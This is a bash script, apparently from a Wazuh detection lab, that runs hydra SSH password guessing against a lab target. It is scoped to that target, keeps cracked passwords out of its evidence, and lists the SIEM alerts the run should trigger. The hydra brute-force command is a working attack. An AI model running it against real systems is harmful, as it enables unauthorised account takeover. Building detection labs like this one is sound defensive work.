#!/usr/bin/env bash
# Purpose: scenario 01, SSH password guessing against VICTIM_USER on the lab target (hydra).
# Runs on: the attack host (wazuh-lab), against TARGET_IP only.
# Output:  evidence/scenario01-<time>/ with start/end time and whether a password was found (never the password).
# shellcheck source=scenarios/_scope.sh
source "$(dirname "$0")/_scope.sh"
require_lab_target "${1:-$TARGET_IP}"
command -v hydra >/dev/null || { echo "Install hydra first: sudo apt install hydra" >&2; exit 1; }

start_evidence scenario01
found=$(mktemp)   # Why: hydra writes the cracked password here; keep it out of evidence/ and the repo
trap 'rm -f "$found"' EXIT
# -t 4 keeps sshd from dropping connections; -f stops at the first valid password, like an attacker would.
hydra -l "$VICTIM_USER" -P "$ROOT/lab/weak-passwords.txt" -t 4 -f -o "$found" "ssh://$TARGET_IP" \
  | grep -vi 'password:' > "$OUT/hydra.log" || true
if grep -q "login: $VICTIM_USER" "$found"; then echo "password found: yes" | tee "$OUT/result"; else echo "password found: no" | tee "$OUT/result"; fi
end_evidence
echo "Expect in the SIEM: 5760 then 5763 (level 10); after the successful login, 100101 (level 13) if the success event arrives."
